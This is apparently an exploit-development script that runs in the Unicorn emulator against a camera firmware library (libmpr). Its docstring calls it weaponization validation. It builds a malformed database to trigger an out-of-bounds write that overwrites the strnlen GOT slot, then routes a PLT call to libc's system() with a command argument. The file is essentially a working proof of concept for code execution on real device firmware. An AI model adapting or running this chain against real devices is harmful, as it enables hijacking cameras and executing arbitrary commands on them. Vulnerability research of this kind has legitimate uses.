#!/usr/bin/env python3
"""武器化验证：用原指令把 target 地址写进真实 strnlen@GOT，再经真实 strnlen@PLT 调用。

与 harness.py 的差别：libmpr 映射到高地址 BASE，使写原语
  dst = gp_db[1] + 0x10000 + (u32)(idx*recsize) + 10
真的落在 libmpr 自己的 .got.plt 槽上（不是"伪造 GOT 镜像"）。
"""
import json
import struct
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
sys.dont_write_bytecode = True

import harness as H
import gen_db
from unicorn import Uc, UcError, UC_HOOK_CODE, UC_HOOK_MEM_READ_UNMAPPED
from unicorn import UC_ARCH_ARM64, UC_MODE_ARM
from unicorn.arm64_const import (UC_ARM64_REG_X0, UC_ARM64_REG_X1, UC_ARM64_REG_X2,
                                 UC_ARM64_REG_X3, UC_ARM64_REG_SP, UC_ARM64_REG_LR,
                                 UC_ARM64_REG_X29, UC_ARM64_REG_PC)
from elftools.elf.elffile import ELFFile

BASE = 0x7F2A3B4C0000          # libmpr 基址（高地址，写原语可达）
SLOT = 0x42D4B0                 # strnlen@got（libmpr 偏移）
DELTA = 0x61DE8000              # LAYOUT M1 实测 libmpr - gp_db[1]
POOL = BASE - DELTA             # gp_db[1] 媒体池
LAND = 0x7F3C5D6E70D0           # 受控落点（模拟 libc system 的绝对地址）
PAD = LAND & ~0xFFF
LOG = 0x7F3C5D6E8000
CALLSITE = 0x1F2AC0             # sub_1f2a78 内 bl strnlen
CMD = b"id"


def ptr_bytes(v):
    b = v.to_bytes(6, "little")
    assert 0 not in b, "指针含 NUL，无法经字符串写原语落地: " + b.hex()
    return b


def load_at(uc, path, base):
    """把 ELF 按 base+link_addr 映射，并按 base 落地重定位。"""
    segs = []
    with open(path, "rb") as f:
        elf = ELFFile(f)
        for seg in elf.iter_segments():
            if seg["p_type"] != "PT_LOAD":
                continue
            start = base + seg["p_vaddr"]
            memsz = seg["p_memsz"]
            uc.mem_map(start & ~0xFFF, ((start & 0xFFF) + memsz + 0xFFF) & ~0xFFF,
                       H.UC_PROT_ALL)
            uc.mem_write(start, seg.data())
            segs.append((start, memsz))
        dynsym = elf.get_section_by_name(".dynsym")
        und = {}
        n = 0
        for name in (".rela.dyn", ".rela.plt"):
            sec = elf.get_section_by_name(name)
            if sec is None:
                continue
            for r in sec.iter_relocations():
                loc = base + r["r_offset"]
                t = r["r_info_type"]
                if t == 1027:
                    val = base + r["r_addend"]
                elif t in (1025, 1026):
                    sym = dynsym.get_symbol(r["r_info_sym"])
                    if sym["st_shndx"] == "SHN_UNDEF":
                        val = 0
                        und[loc] = sym.name
                    else:
                        val = base + sym["st_value"]
                elif t == 257:
                    sym = dynsym.get_symbol(r["r_info_sym"])
                    val = base + sym["st_value"]
                    if sym["st_shndx"] == "SHN_UNDEF":
                        und[loc] = sym.name
                else:
                    continue
                uc.mem_write(loc, (val & 0xFFFFFFFFFFFFFFFF).to_bytes(8, "little"))
                n += 1
    return segs, und, n


def plt_target(uc, base, callsite):
    """解 bl 立即数，得到 strnlen@plt 的地址。"""
    w = struct.unpack("<I", uc.mem_read(base + callsite, 4))[0]
    assert (w >> 26) == 0x25, hex(w)          # BL
    imm = w & 0x3FFFFFF
    if imm & 0x2000000:
        imm -= 1 << 26
    return base + callsite + imm * 4


LIBC = "/home/choco/Downloads/20261009sony7c2/final/a7m5-qemu/runtime/original-root/lib/aarch64-linux-gnu/libc-2.31.so"
LC_BASE = 0x7F5A6B7C0000
SYSTEM = 0x40598


def stage(landing, libc=False, label="stage1"):
    target = ptr_bytes(landing)
    prod = (DELTA + SLOT - 0x10000 - 10) & 0xFFFFFFFF
    spec = {"recsize": prod, "count": 2, "used": [0], "payload": 0x90, "strblk": 0x95}
    db = gen_db.build(prod, 2, [0], target, payloadsize=0x90, strblk=0x95)
    idx = gen_db.find_next_index(db, 2, 0)
    res = {"stage": label, "base": hex(BASE), "slot": hex(BASE + SLOT), "pool": hex(POOL),
           "recsize": hex(prod), "idx": idx, "target": hex(landing),
           "target_bytes": target.hex(), "db_bytes": len(db)}

    uc = Uc(UC_ARCH_ARM64, UC_MODE_ARM)
    segs, und, nrel = load_at(uc, H.LIB, BASE)
    res["segments"] = [[hex(a), m] for a, m in segs]
    res["relocs"] = nrel

    # 公共页：桩、guard、堆、栈、媒体池
    uc.mem_map(H.TRAMP, 0x40000, H.UC_PROT_ALL)
    uc.mem_map(H.GUARD, 0x1000, H.UC_PROT_ALL)
    uc.mem_map(H.HEAP, 0x400000, H.UC_PROT_ALL)
    uc.mem_map(H.STACK, 0x100000, H.UC_PROT_ALL)
    stubs = H.Stubs()
    hp = H.HEAP
    uc.mem_write(hp, struct.pack("<QQ", H.HEAP + 0x1000, H.HEAP + 0x1000))
    stubs.flush(uc)
    uc.mem_write(BASE + H.GOT_CHK_GUARD, H.GUARD.to_bytes(8, "little"))
    uc.mem_write(H.GUARD, H.GUARD_VALUE.to_bytes(8, "little"))

    uc.mem_map(POOL, 0xA00000, H.UC_PROT_ALL)
    uc.mem_write(POOL, db)
    uc.mem_write(BASE + H.S_GP_DB + 8, POOL.to_bytes(8, "little"))
    uc.mem_map(H.ONMEM, 0x40000, H.UC_PROT_ALL)
    uc.mem_write(BASE + H.S_GP_ONMEM + 8, H.ONMEM.to_bytes(8, "little"))

    # 未定义依赖 -> 桩；strnlen 首次必须是"正确实现"，之后才被劫持
    impl = {"__strncpy_chk": stubs.get("strncpy_chk"), "strnlen": stubs.get("strnlen"),
            "strncpy": stubs.get("strncpy"), "memset": stubs.get("memset"),
            "memcmp": stubs.get("memcmp"), "__stack_chk_fail": stubs.get("brk"),
            "malloc": stubs.get("malloc", heap=hp), "_Znwm": stubs.get("malloc", heap=hp),
            "_Znam": stubs.get("malloc", heap=hp), "realloc": stubs.get("ret0"),
            "free": stubs.get("ret0")}
    bound = {}
    for loc, name in sorted(und.items()):
        if name in impl:
            uc.mem_write(loc, impl[name].to_bytes(8, "little"))
            bound[name] = hex(loc)
    res["bound"] = bound
    stubs.flush(uc)
    # SetFlushArea* 依赖 libstdc++ 容器，与写几何无关（沿用 harness 的处理）
    for a, why in ((0x1F0250, "SetFlushAreaHeader"), (0x1F18C4, "SetFlushArea")):
        uc.mem_write(BASE + a, stubs.code("ret"))

    # 受控落点页：ret + 记录进入；libc 模式下改为映射真实 libc
    pad = landing & ~0xFFF
    if libc:
        lsegs, lund, lnrel = load_at(uc, LIBC, LC_BASE)
        res["libc_segments"] = [[hex(a), m] for a, m in lsegs]
        res["libc_relocs"] = lnrel
        res["libc_unresolved"] = len(lund)
        res["system"] = hex(LC_BASE + SYSTEM)
    else:
        uc.mem_map(pad, 0x3000, H.UC_PROT_ALL)
        uc.mem_write(pad, (0xD65F03C0).to_bytes(4, "little") * (0x3000 // 4))

    slot_before = bytes(uc.mem_read(BASE + SLOT, 8))
    res["slot_before"] = slot_before.hex()
    res["plt_strnlen"] = hex(plt_target(uc, BASE, CALLSITE))

    # ---- 第一跳：原指令写 GOT ----
    pbuf = H.HEAP + 0x20000
    uc.mem_write(pbuf, target + b"\x00")
    outv, lenout = H.HEAP + 0x30000, H.HEAP + 0x30010
    uc.mem_write(outv, b"\xee" * 8)
    uc.mem_write(lenout, b"\xee" * 8)
    uc.mem_write(H.STACK, bytes(0x100))
    uc.reg_write(UC_ARM64_REG_SP, H.STACK + 0x80000)
    uc.reg_write(UC_ARM64_REG_X29, 0)
    uc.reg_write(UC_ARM64_REG_LR, H.SENTINEL)
    uc.reg_write(UC_ARM64_REG_X0, 1)
    uc.reg_write(UC_ARM64_REG_X1, pbuf)
    uc.reg_write(UC_ARM64_REG_X2, outv)
    uc.reg_write(UC_ARM64_REG_X3, lenout)

    hits = []
    uc.hook_add(UC_HOOK_CODE, lambda u, a, sz, _: hits.append(hex(a)),
                begin=BASE + H.ENTRY_CREATE_STRING, end=BASE + H.ENTRY_CREATE_STRING + 4)
    err = None
    try:
        uc.emu_start(BASE + H.ENTRY_CREATE_WRAPPER, H.SENTINEL, count=4_000_000)
    except UcError as e:
        err = str(e)
    res["write_err"] = err
    res["create_string_entered"] = bool(hits)
    res["w0"] = uc.reg_read(UC_ARM64_REG_X0) & 0xFFFFFFFF
    slot_after = bytes(uc.mem_read(BASE + SLOT, 8))
    res["slot_after"] = slot_after.hex()
    res["slot_equals_target"] = slot_after == landing.to_bytes(8, "little")
    res["slot_before_window"] = bytes(uc.mem_read(BASE + SLOT - 0x10, 0x20)).hex()

    # ---- 第二跳：真实 strnlen@PLT -> GOT -> 落点 ----
    cmdbuf = H.HEAP + 0x40000
    uc.mem_write(cmdbuf, CMD + b"\x00")
    faults = []
    landed = []
    lo, hi = (LC_BASE + SYSTEM, LC_BASE + SYSTEM + 8) if libc else (pad, pad + 0x3000)
    uc.hook_add(UC_HOOK_CODE,
                lambda u, a, sz, _: landed.append((hex(a), hex(u.reg_read(UC_ARM64_REG_X0)))),
                begin=lo, end=hi)
    uc.reg_write(UC_ARM64_REG_X0, cmdbuf)
    uc.reg_write(UC_ARM64_REG_X1, 0x100)
    uc.reg_write(UC_ARM64_REG_LR, H.SENTINEL)
    uc.hook_add(UC_HOOK_MEM_READ_UNMAPPED,
                lambda u, acc, addr, size, val, _: faults.append(
                    {"addr": hex(addr), "size": size,
                     "pc": hex(u.reg_read(UC_ARM64_REG_PC))}))
    err2 = None
    try:
        uc.emu_start(plt_target(uc, BASE, CALLSITE), H.SENTINEL, count=100_000)
    except UcError as e:
        err2 = str(e)
    res["call_err"] = err2
    res["unmapped_reads"] = faults[:4]
    res["pass_scope"] = "slot byte-exact + dispatch reaches target; NOT a claim that the callee completed"
    res["landed"] = landed[:4]
    res["dispatch_ok"] = bool(landed)
    if landed:
        res["landed_arg"] = bytes(uc.mem_read(cmdbuf, len(CMD))).decode()

    ok = res["slot_equals_target"] and res["dispatch_ok"]
    res["verdict"] = "PASS" if ok else "FAIL"
    print(json.dumps({k: res[k] for k in ("stage", "target_bytes", "slot_after",
                                          "slot_equals_target", "plt_strnlen", "landed",
                                          "landed_arg", "verdict", "write_err", "call_err")
                      if k in res}, indent=1))
    return res


if __name__ == "__main__":
    sys.dont_write_bytecode = True
    out = {}
    out["stage1_marker"] = stage(LAND, libc=False, label="stage1_marker")
    out["stage2_system"] = stage(LC_BASE + SYSTEM, libc=True, label="stage2_system")
    logs = HERE / "logs"
    logs.mkdir(exist_ok=True)
    (logs / "weaponize.json").write_text(json.dumps(out, indent=1))
    ok = all(v["verdict"] == "PASS" for v in out.values())
    print("\nOVERALL:", "PASS" if ok else "FAIL")
    sys.exit(0 if ok else 1)
